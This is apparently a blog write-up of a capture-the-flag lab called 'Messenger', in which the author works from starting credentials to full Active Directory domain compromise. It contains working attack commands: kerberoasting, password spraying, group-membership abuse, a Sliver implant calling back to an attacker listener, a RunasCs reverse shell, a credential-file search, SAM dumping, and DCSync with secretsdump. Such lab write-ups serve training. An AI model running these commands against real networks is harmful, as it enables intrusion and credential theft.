---
title: "A learning opportunity - Messenger (HackSmarter)"
date: 2026-12-19T20:20:00-08:00
draft: false
tags: ["hacksmarter", "active-directory", "windows", "messenger", "writeup"]
categories: ["Writeups"]
cover:
  image: "messenger-01.png"
  relative: true
  alt: "Messenger box overview"
ShowToc: true
TocOpen: false
---
**Box Difficulty**: Medium

**Author**: Lain Kusanagi

**Objective**: Assumed breach scenario, make it as far as we can.

Starting credentials

```
Username: kyoma
Password: FutureGadget17
```

First thing I did was add all of our hosts to a `hosts.txt` file.

![](messenger-02.png)

That way we can do enumeration on all hosts at once, especially when we get new credentials.

![](messenger-03.png)

Should look something like this.

Here is our `/etc/hosts` file.

![](messenger-04.png)

We will most likely be using a `generate-hosts` flag on all hosts we have SMB on, just so it's easier for us to get some more hostnames.

First server we want to check on is MSGSRV01. I'm making the assumption that's our starting point. We can also confirm our credentials work against the DC if we want.

```
nxc smb 10.1.30.38 -u 'kyoma' -p 'FutureGadget17' --shares
```
![](messenger-05.png)

Confirmed! Working credentials.

Let's add the `sern.local` to our `/etc/hosts` for DC01.

So let's get our first server's port scan in. And then we can do the rest as well. Thankfully for us, all of these appears to be in the same subnet, so we are able to scan them without  pivoting (hopefully).

## MSGSRV01 Port scan
```
Open 10.1.175.21:139
Open 10.1.175.21:445
Open 10.1.175.21:3389
Open 10.1.175.21:5985
```

## FILESRV01 Port scan

```
Open 10.1.170.38:135
Open 10.1.170.38:139
Open 10.1.170.38:445
Open 10.1.170.38:3389
Open 10.1.170.38:5985
Open 10.1.170.38:49668
Open 10.1.170.38:49669
```

## DC01 Port scan

```
Open 10.1.30.38:53
Open 10.1.30.38:88
Open 10.1.30.38:139
Open 10.1.30.38:135
Open 10.1.30.38:389
Open 10.1.30.38:445
Open 10.1.30.38:464
Open 10.1.30.38:593
Open 10.1.30.38:636
Open 10.1.30.38:3268
Open 10.1.30.38:3269
Open 10.1.30.38:3389
Open 10.1.30.38:5985
Open 10.1.30.38:9389
Open 10.1.30.38:49664
Open 10.1.30.38:49667
Open 10.1.30.38:49669
Open 10.1.30.38:49674
Open 10.1.30.38:49687
Open 10.1.30.38:58637
Open 10.1.30.38:58648
```

Looks like SMB, RDP, and WIN-RM.

Before we get too far, let's check what our current user can do on this machine.

```
nxc winrm MSGSRV01 -u 'kyoma' -p 'FutureGadget17'
nxc rdp MSGSRV01 -u 'kyoma' -p 'FutureGadget17' 
```

![](messenger-06.png)

No `winRM`, and no `RDP`. But it shows a `+` that's green? Well, that means the credentials work at least. But in my experience, nxc will use (Pwn3d!) next to the authentication when it can `RDP`.

So let's move on.

![](messenger-07.png)

We tried looking at shares.

```
nxc smb MSGSRV01 -u 'kyoma' -p 'FutureGadget17' --shares
```

And lastly, let's get some hosts for this machine.

```
nxc smb MSGSRV01 -u 'kyoma' -p 'FutureGadget17' --generate-hosts-file msg_srv_hosts.txt
```

![](messenger-08.png)

Let's go ahead and add that to our `/etc/hosts`.

And it appears nothing as well. Maybe this is not our starting point.

We could try to get a list of users against the `DC` in the meantime, using `LDAP`.

![](messenger-09.png)

Nice. `LDAP` is working for queries it appears, and we can keep a list of these users on the `DC`.

You can actually append the `--users-export` flag to the end of this command after the username and password to create a `.txt` file of the users.

It's a good idea to have a list of users so we can spray passwords later if needed.

```
nxc ldap DC01.sern.local -u 'kyoma' -p 'FutureGadget17' --users-export users.txt
```

We tried our access to the `FILESRV01` server.

![](messenger-10.png)

```
nxc winrm MSGSRV01 -u 'kyoma' -p 'FutureGadget17'
nxc rdp MSGSRV01 -u 'kyoma' -p 'FutureGadget17' 
```

Nothing there. Let's check `SMB`.

```
nxc smb FILESRV01 -u 'kyoma' -p 'FutureGadget17' --shares
```

![](messenger-11.png)

We see some interesting shares we can't read at this time.  `HR` and `DEV`. 

In opinion, we have pretty much exhausted most avenues for our current user on the specific servers. Let's try and see what we have going on the `DC01`.

We could collect the bloodhound data, but we can check a few things using `bloodyAD` that's a bit quicker. We can still grab Bloodhound data in the background, it we are able to.

First thing I check if our user can write to any objects.

```
bloodyAD --host 10.1.30.38 -d sern.local -u 'kyoma' -p 'FutureGadget17' get writable
```

![](messenger-12.png)

Doesn't look like it. We can see if there are any `kerberoastable` accounts using `LDAP` queries.


```
nxc ldap DC01.sern.local -u 'kyoma' -p 'FutureGadget17' --kerberoasting kerberoast.txt
```

![](messenger-13.png)

Success! We have a kerberoastable users, `[REDACTED]`.

Let's check if we can get a password. 

```
hashcat kerberoast.txt /usr/share/wordlists/rockyou.txt
```

![](messenger-14.png)

Great screenshot, right? You got to try yourself!

Now, let's basically repeat our process that we did with our current user.

First thing with a new password, let's spray all users with this password on the DC so we can check for any accounts that may use this password too.

```
nxc smb DC01.sern.local -u users.txt -p '[REDACTED]' --continue-on-success
```

![](messenger-15.png)

Just the one we got, awesome.

I checked the `SMB` on both servers that aren't the DC, we are still not able to read those shares.

![](messenger-16.png)

Let's check for access on any of them for RDP or winRM.

Nothing again! Interesting. I double checked by trying to log in with `Remmina` myself on all servers.

![](messenger-17.png)

Now, maybe it's a good idea to get bloodhound data.

![](messenger-18.png)

Before we look through it, we can see what our current user can write to using `bloodyAD` again.

```
bloodyAD --host 10.1.30.38 -d sern.local -u '[REDACTED]' -p '[REDACTED]' get writable --otype GROUP --detail
```

![](messenger-19.png)

That `File Management` stands out to me. It looks like a group. Let's take a closer look.

```
bloodyAD --host 10.1.30.38 -d sern.local -u '[REDACTED] -p '[REDACTED]' get writable --otype GROUP --detail
```

![](messenger-19.png)

In the meantime, I decided to check for certificates to see if our user can expose any vulnerabilities there.

![](messenger-20.png)

Nothing here it seems.

I used `bloodyAD` to try and give myself owner of this group, full control, no luck. Only was able to add myself to the group.

```
bloodyAD --host 10.1.30.38 -d sern.local -u '[REDACTED]' -p '[REDACTED]' add groupMember "File Management" '[REDACTED]'
```

![](messenger-21.png)

Let's recheck those shares.

![](messenger-22.png)

Look that's new! 

Let's see what we can read.

Wait.. ? We can read `ADMIN$` and `C$`?

Let's check the `DEV` and `HR` shares first. We can also write to them. Good to know.

We can keep using `nxc` to read the share.

```
nxc smb FILESRV01 -u '[REDACTED]' -p '[REDACTED]' --share 'DEV' --dir
```

![](messenger-23.png)

The most interesting file to me is that one that has "config" in the name.

Let's grab that one first and take a look.

```
nxc smb FILESRV01 -u '[REDACTED]' -p '[REDACTED]' --share 'DEV' --get-file 'ipython_notebook_config.py' python_notebook.py
```

Ooo a plaintext password!

![](messenger-24.png)

This is where I like to create a `passwords.txt` file to keep our passwords we find close to us.

It's also why it's a good idea to keep things organized so I can use a command like this:


```
nxc smb hosts.txt -u users.txt -p passwords.txt --continue-on-success
```

And we get lots of information back.

You'll just have to believe me, we get a new user, lol.

![](messenger-25.png)

Let's see what our user can do.

We finally have a user that can `winRM`! And it's on the `FILESRV01`.

![](messenger-26.png)


Here's a list of users.

![](messenger-27.png)

We run a `whoami /all` and we see nothing interesting.

Let's check `Powershell History`.

```
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

Nothing.

Remember we still have the `HR` share to check if we need to.

We check localgroups with `net localgroups` 

![](messenger-28.png)

Nothing crazy.

Let's do a bit more manual enumeration before we use any automation tools.

We try `netstat -ano` and don't get anything out of the ordinary.

![](messenger-29.png)

All the ports I think are available to us already.

I check running processes with `Get-Process` in PowerShell.

```
Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
     76       6      828       4376              1824   0 AggregatorHost
    203      12    18976      19704              3832   0 amazon-ssm-agent
    357      15     1872       6176               468   0 csrss
    174      11     1780       5988               540   1 csrss
    214      18     3232      11956              3216   0 dllhost
    635      26    15396      40748              1216   1 dwm
     39       6     1336       4140               828   0 fontdrvhost
     39       6     1484       4480               832   1 fontdrvhost
      0       0       60          8                 0   0 Idle
    463      26    10396      44228              3100   1 LogonUI
   1212      32     5612      25240               692   0 lsass
    218      14     2640       4900              2692   0 MicrosoftEdgeUpdate
    438      17     7616      21076              2056   0 MpDefenderCoreService
    241      14     2896      11200              2088   0 msdtc
    595     267   280276     291148              1452   0 MsMpEng
      0      12     1792      68280                96   0 Registry
    381      14     4036      12368               672   0 services
     57       3     1088       1244               344   0 smss
    448      22     5456      17120              1896   0 spoolsv
    157      10     1688       8564              1752   0 SppExtComObj
    245      12     7212      15080              1500   0 sppsvc
   1240      46    19136      54124                 8   0 svchost
    627      22     5404      19368               248   0 svchost
    541      30    10984      22368               536   0 svchost
    686      20     4976      17620               804   0 svchost
    582      17     3312      10012               916   0 svchost
    562      18    12724      21432              1036   0 svchost
    651      62     7064      28120              1040   0 svchost
    225      14     1804       9064              1056   0 svchost
    928      65    15108      37068              1148   0 svchost
    419      32     9164      19132              1316   0 svchost
    284      15     3344      16536              1392   0 svchost
    295      12     1944       9340              1424   0 svchost
    426      25     3508      16760              1744   0 svchost
    539      24    14780      31956              2000   0 svchost
    334      17    11176      15920              2008   0 svchost
    151       9     1720       7976              2076   0 svchost
    205      11     2176       9324              2152   0 svchost
    138       9     3932      11332              2520   0 svchost
    167      11     1804       7756              2664   0 svchost
   1368       0       44        144                 4   0 System
    129       9     1580       6776              1788   0 vm3dservice
    129      10     1684       7152              2276   1 vm3dservice
    154      11     1368       7420               588   0 wininit
    228      13     2832      12436               604   1 winlogon
    870      29    65696      85912       1.17    656   0 wsmprovhost
```

Nothing interesting to me here, either.

I check the `PS-ReadlineOption` save path for `PowerShell`.

![](messenger-30.png)

Nothing there as well.

At this point I wanted to practice my sliver and I know you do an `audit` with that tool.

I started `Sliver`.

```
sudo systemctl start sliver
sliver
```

![](messenger-31.png)

I generated an agent for us to use.

```
generate --mtls 10.200.123.210:8888 --save ~/HackSmarter/Messenger/ --os windows
```

Let's see if we can move it over there.

![](messenger-32.png)

Got denied.

Hmm. I'm not sure if my user is not allowed to use `Invoke-WebRequest` or not.

I'm just going to try `wget`.

We started a listener on `sliver`.

```
mtls --lhost 10.200.123.210 --lport 8888
```

![](messenger-33.png)

We get a session!

I tried using the `sharpup` module with `audit` to check for privilege escalation.

![](messenger-34.png)

Nothing? 

I got `PowerUp` over to the host and checked it. Used sliver's `upload` feature.

![](messenger-35.png)

We use `Import-Module .\TempPowerUp.ps1` to load the module.

Running `Invoke-AllChecks`. 

**![](messenger-36.png)

We run it.

Try to `evil-winrm` as the user, no luck.

Not sure if this works, I guess we can try SMB against the server?

I decide to look online and see if there is a POC somewhere.

https://github.com/djhohnstein/wlbsctrl_poc

I couldn't figure this out because it required compiling that I don't understand. 

I checked the `hacktricks` wiki and looked for something that creates a user.

![](messenger-37.png)

I checked the how the file works in the PowerUp module, it looks like it might be failing because no output redirection allowed.

I tried creating a `DLL` with Meterpreter and replacing it. I was not able to find the service that runs with this `.DLL`.

![](messenger-38.png)

No clue what to do now.

I tried looking through `Public`, `Administrator`, and `[REDACTED]`. No go.

This is where I decided to go look through Bloodhound and check our user.

 Started `BloodHound`, ingested the data, and going from there.

Nothing. I'm going back to look into `HR`.

Went through all the files.


![](messenger-39.png)

Really nothing in here. Just some typical HR stuff.

I used a giant PowerShell one-liner to look through the entire computer LOL.

```
Get-ChildItem -Path C:\ -Recurse -Force -Include *.config,*.ini,*.xml,*.bak,*.txt,*.ps1,*.log,*.json,*.yml,*.yaml,*.env,*.cs,*.vb,*.vbs,*.key,*.pem,*.crt,*.rdp,*.kdbx -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -notmatch '(C:\\Windows)' } | Select-String -Pattern "pwd=", "password=", "username=", "user=", "pass="
```

Getting very desperate at this point.

That didn't work.

I used `findstr /si password *.txt, ini, config

I searched for our specific user as well.

Checked `schtasks` with..

```
schtasks /query /fo LIST /v
```

Nothing. 

I attempted to use `PrivescCheck.ps1` because `winPEAS` is always a little funny on `winRM`.

Nothing there as well.

Maybe we can check for running processes?

Nothing. 

Can we try to run a commands as another user? I think `RunasCs.exe`.

We remember we were not able to `RDP` as [REDACTED].

With my `sliver` agent still active, I sent this over.

![](messenger-40.png)

Let's see if there's anything in the `[REDACTED]` folder we haven't seen, we couldn't access it.

I tried this.

```
\TempRunasCs.exe [REDACTED] [REDACTED] whoami --bypass-uac
```


![](messenger-41.png)

I think we go get ourselves a shell if we put a reverse shell into the Temp folder, but I just want to read the home folder first.


![](messenger-42.png)

Is this some permission error?

Nvm I'm doing it wrong.

It's "cmd /c whoami /all" I got lucky with the first one.

![](messenger-43.png)

I tried to see if there was some hidden folder in the desktop.

![](messenger-44.png)

I looked at a peak of Zephyr's [writeup](https://www.zephyrph.site/#/writeups/messenger). I know where I should go from here.

Let's go for a shell!

https://github.com/martinsohn/PowerShell-reverse-shell/blob/main/powershell-reverse-shell.ps1

Going to add this to `C:\Temp` then have the user run the shell.


![](messenger-45.png)

Grabbed that powershell, changed these.

![](messenger-46.png)

Set up listener.


![](messenger-47.png)

Tried it like this but it wasn't going through.

I noticed my IP was wrong and changed, it but no luck.

I think I gotta make it an `exe`.

I used this reverse shell that I use consistently.

https://github.com/izenynn/c-reverse-shell

![](messenger-48.png)


Started the python server.

![](messenger-49.png)

Got it over.

```
.\TempRunasCs.exe [REDACTED] [REDACTED] "cmd /c C:\Temp\Reverse.exe" --bypass-uac -logon-type 8
```

![](messenger-50.png)

And we finally got a reverse shell!

![](messenger-51.png)

Apparently, you can enable privileges that are disabled on your account? I just learned this from the writeup from Zephyr I mentioned earlier.

![](messenger-52.png)

It does work! 

Let's backup SAM, SYSTEM, SECURITY with `reg save` since we have Backup and Restore.

We hopped back on `evil-winrm` for our other user and downloaded them.

We used impacket secretsdump with a local flag to view the contents.

![](messenger-53.png)

We got full control now! And another user!

Let's get persistence on the other machine first.

We login as `Administrator` and reset password. Sweet.

I checked our new user and see what they could access.

![](messenger-54.png)

We got `winRM` access to a new machine.

We `winRM` in and we see a reminders.xls file in the Desktop.

![](messenger-55.png)

Download it with `winRM` using `download reminders.xls`

![](messenger-56.png)

Now we got some more creds? Let's spray on all accounts.

![](messenger-57.png)

Yep! We got one more.

We check certificates and get writable. Nothing. Maybe it's priv-esc time on Wkst?

Checking through the files on the workstation, I find this?

![](messenger-58.png)

Can't read it though.

![](messenger-59.png)

This has got to be something.

I need to investigate this somehow.

![](messenger-60.png)

![](messenger-61.png)

I think we got to go into here and look! Look's like this might be running it locally.

We portfwd the 14123 port, I think that's the client interface.


![](messenger-62.png)

We use the credentials we just got.

![](messenger-63.png)

And boom! Another password.

![](messenger-64.png)

Yep! We good!

![](messenger-65.png)

Our user has WriteDacl over the Domain?

![](messenger-66.png)

Looks like a DCSync.

```
## bloodyAD --host 10.1.30.38 -d sern.local -u '[USER]' -p '[REDACTED]' add dcsync 'user'
```

![](messenger-67.png)

We now can use impacket secretsdump once we do the DCsync.


```
## impacket-secretsdump sern.local/[REDACTED]:'[REDACTED]'@10.1.30.38
```
![](messenger-68.png)

DOMAIN IS OWNED! GG!!!!!!

![](messenger-69.png)

